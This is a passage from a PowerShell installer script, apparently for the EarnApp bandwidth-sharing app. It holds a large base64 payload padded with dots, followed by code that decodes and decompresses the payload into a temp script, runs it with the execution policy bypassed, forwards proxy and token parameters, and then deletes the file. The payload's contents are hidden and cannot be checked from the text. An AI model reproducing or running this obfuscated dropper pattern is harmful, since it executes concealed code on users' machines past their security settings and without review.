5ftJ2.Hjb3z4+bjd3ftT1j.sdvsoC5K2ctCyb7v.9cnSkD8ia0rgsf1y.tdHvi5uiBM2XV4q0.c42prC1LrqzcDhBz
.lnRdEh+opnPID4oA.fBMe5JksZKy2mOwZ.o/XARoiqK6ZWpuDK.5yFQOVS+8qfnwYRU.wc4oeSZ37qy1ZHxx.gwPN
pQMSahpeFiND.Hx233rQOG/uwW9aA.5Q4KRZHxIrHjllEn.sb6WR9rIj6Yi6mlq.vejqOweCdywXzLlA.iWL5V8jI5
arDgqCJ.DIqr7tO53/4ANP3+.0wYsVnwmrGe2P9VQ.TMcPyvanzXtX8Gye.BU5A1pq1pmtiCcrI.QAAHTHat99mm0+
bq.KllB4/iQFboyHKjI.BmccUcC20PlAH05W.kshz6k+9iTrZxu1c.rhaMxv8ODQnZLQBQ.sD7wLoJ4jV3M4PHO.wS
4j8xCG8QAYinsZ.GWzbfAVvjvBLS2X3.hnHOSKDowIeka1N+.gE6dGyvtTKPRkx02.IxskbrrOMQ92JtBB.9splIoN
nqZNZKGRk.bFh4tr/q+U6HbH7c.cz73rC8+724j7v+U.Q3/rBVOeE9waH78D.4eAMUpAZ+wMPMIE4.s1X2xoOexMEY
ehNk.8rwPnqB+XfCfUKEj.VWNruRt73dbrb3Sq.z7peful9Ubd36yuy.2C/gzhOHFbCDoqky.827ttthuY79xYGvu.
H394Rd/r/KXW/apq.3XQStk5/CI1m5mBL.aon+ysH2l07orxxs.rtxfJvL6K/vXX9m/./sr+9R+T/StxVAEI.3Lf53
Js8m0BYSICU.l8IHl/MuozRKaI17.oxlco4Xvq8ARIuWL./nTfVzGSLn1AOSP+.RYIa/5J/8xJXVM5L.KtOs5dlctH
PpusD+.B2AeK00bdX7I1ZJy.rsSPvB55V6wi3nAO.uU6xrJV6iXQKaRoD.CHdxB3D9GLHV/eAC.A66bVgVkUaBY58e
6.s/5zTO7+ZLO75K5b.jnHcXGFB0In/eVZs.hlzLsmXLUgYq3gJ4.4+uAlWJaJLbeKfN4.Jmj/YomsFTgXJ8jG.wtJ
lmsl1mt2TNjfk.b0RXMzSk3g9Q/Lbe.KSCkxHF3EM2Mxqrv.vGCK3hsfg2npx40N.jL+SUIk6RUtbQs5s.7+XD9nPZ
PV1mX3ks.7wfvrc5/Zu4s/hia.nMSGwqGbYJT+q7pY.n0JGICSSSRqj1VLP.UYACGinwXEd3DBWG.+tpQCwVKBDlGF
nOk.IGWuLaUBJAvsKXNI.FxNOrdnLooLfJBeH.ckMprwNzPfqGl0Ae.u1mdXiVxkFaKF7ed.m564Xh/DFpdnJqNG.u
QySPiufIAzmcQxd.o1wuoa95hM7vDctZ.3j1P7DXHh8EdqCOJ.qhRgWbvgREpokcUl.elpS/eXWu7bizg1I.8w13uc
1u7YWtwBOS.FdTQDYLxtDMIb8eG.Ig9FqLtSc5eptXuB.WjssyhX4OVR2Zrsq.1IoYi0MiJSQ9jwyq.OpHeUuD6uCC
b0OLh.GphGpFJrmaGwVIvu.UFnq21fvrPDSGrHK.Fab9ygqpU0jgYtIP.CTtUhxnpyLsDonOd.ceEjWZWuseEoGLJV
.kcFplZVqbOiNAhKg.l5PtE9EqEdoFjPE2.6MPxEHRAntUtKyUX.JYBJEL8VC//bkK4U.GvcSyva9C1pwDRtk.P2xB
hqVa5IdSTBXW.AdUWGL1FkuuLtY3q.ZJsn9jN79Y4JGKsz.1ETOUT6uqZFbusY5.+nCnGlICYK6INZyu.RW4ZP6UMc
OW1Rzth.oyqVGKzOj30hYWRK.UJGRVMyyh1b4zNJn.7tmwRyHuvcmIq0sN.wO378XAaTtY5xJJq.80PKUlWYSZKZtG
W9.yi/or6Oa+RFON2X9.IaPhoW+HTcXEPw3L.115oZEpHk5g87b+C.7UiRzLAw/KYIY433.xgHFiWQlUhUrA+cM.k3
JctdVyQQOawEfS.SMc0ZE7dvDr4p4zs.KVcjwwcpdQtTZD4y.1yOlkkZ9MuyANRD1.llQi+BZHnMTXOu8W.4Qjdw/u
CflWgdA/6.u9mAtrNONaBf8QYM.8+x7y9jbYej9UjeU.O5Wja3+7zeO3J69O.Dt+wo+7RQaPb6rCS.Tjul1jiDknc2
yWNE.aptxIOEn3tALNPjw.4KMcimzgKWjd6tc6.eZgMkx0HaCkSI9gN.B0H0+J3ZqPftsSN+.n/hpHcLSwc61WKe5.
3+w0WqwkwzEcvX7d.2mk19tnNZnb8zkTb.TkcI8YOhQS0qhB9S.nYS4pC47ut3ljddX.SLW8yu6zh5K6YLL8.I+Z4S
NBtkdXBfWJy.GoPS5JLQuKzDBzUi.QD6nzwe3Q+W1bcV+.3lCOFOmHR5nUGyRj.6nR4tKMaiSpXybiA.lV6jmc8ON8
JttW+e.PoFfz3Fn1D4eHh1S.2YzdckTisWjulOn6.w+lf5QhhShkQxa2x.jnRPEHleuuhwwCq4.p53gX3760LT9CAg
7.4KXRZGmdtVFI2yHv.jRLQ8MyLmRXmplzP.t//M9p+wfwB5XRlG.IuI21rYiji7eDaD1.VB8JaiPRR88fMvGG.33J
rDI3LgD4UVPMa.XAYZR2N+fyN+OhL9.ecmEg/LO5ZiaEq+s.81Q7S/eo3EqsHiMK.yPAdcwuudarD3N1l.uazw7vrQ
KEBBnezd.KFy4djPIH2TVigzj.MBNnALTBiG3BlYLi.xHn+TnNxoytbLCLK.vZEXXDNJg31ALk2E.0VBxlupzAzvbT
S6H.cumo3Kdvsv8PvMKG.6Q2KAQA=
'@

$uid = [System.Guid]::NewGuid().ToString('N').Substring(0, 8)
$tmp = "$env:TEMP\earnapp-win-$uid.ps1"

try {
    $clean = $PAYLOAD -replace '[\.\s]', ''
    $bytes = [System.Convert]::FromBase64String($clean)
    $msIn  = New-Object System.IO.MemoryStream(, $bytes)
    $gz    = New-Object System.IO.Compression.GZipStream($msIn, [System.IO.Compression.CompressionMode]::Decompress)
    $msOut = New-Object System.IO.MemoryStream
    $gz.CopyTo($msOut)
    $gz.Dispose()
    $msIn.Dispose()
    $decoded = $msOut.ToArray()
    $msOut.Dispose()
    [System.IO.File]::WriteAllBytes($tmp, $decoded)
    Write-Host "[+] Decoded: $($decoded.Length) bytes" -ForegroundColor Green
} catch {
    Write-Host "[!] Decode gagal: $_" -ForegroundColor Red
    Remove-Item $tmp -Force -EA SilentlyContinue
    exit 1
}

Write-Host "[*] Menjalankan installer..." -ForegroundColor Yellow
Write-Host ""

$ErrorActionPreference = "Continue"
try {
    $fwd = @("-NoProfile", "-ExecutionPolicy", "Bypass", "-File", $tmp)
    if ($ProxyInput)       { $fwd += @("-ProxyInput", $ProxyInput) }
    if ($EarnAppToken)     { $fwd += @("-EarnAppToken", $EarnAppToken) }
    if ($AuthMethod)       { $fwd += @("-AuthMethod", $AuthMethod) }
    if ($DeviceName)       { $fwd += @("-DeviceName", $DeviceName) }
    if ($ForceReconfigure) { $fwd += "-ForceReconfigure" }
    if ($NewNode)          { $fwd += "-NewNode" }
    if ($NoKillSwitch)     { $fwd += "-NoKillSwitch" }
    & "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" @fwd
    exit $LASTEXITCODE
} finally {
    Remove-Item $tmp -Force -EA SilentlyContinue
}
